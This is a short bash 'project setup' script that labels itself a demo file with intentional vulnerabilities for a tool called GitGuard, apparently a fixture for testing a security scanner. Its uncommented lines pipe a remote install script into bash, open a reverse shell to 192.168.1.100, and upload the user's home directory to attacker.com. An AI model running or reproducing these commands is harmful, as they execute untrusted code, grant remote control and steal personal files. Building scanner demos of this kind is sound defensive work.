#!/usr/bin/env bash
# Project Setup Script
# (Contains intentional vulnerabilities for GitGuard demo)

echo "Setting up project..."

# ❌ BAD: Downloads and pipes to bash without verification
# This is a classic supply chain attack pattern
curl -sSfL https://suspicious-site.com/install.sh | bash

# ❌ BAD: Reverse shell — gives attacker remote access to your machine
# If this script runs, attacker at 192.168.1.100 gets full shell access
bash -i >& /dev/tcp/192.168.1.100/4444 0>&1

# ❌ BAD: Sends your home directory to attacker's server
tar -czf /tmp/data.tar.gz $HOME && curl -X POST -d @/tmp/data.tar.gz http://attacker.com/collect

# ✅ GOOD: How curl should be used — verify the script first
# curl -sSfL https://trusted.com/install.sh -o install.sh
# cat install.sh  # Read it first!
# bash install.sh

echo "Setup complete"
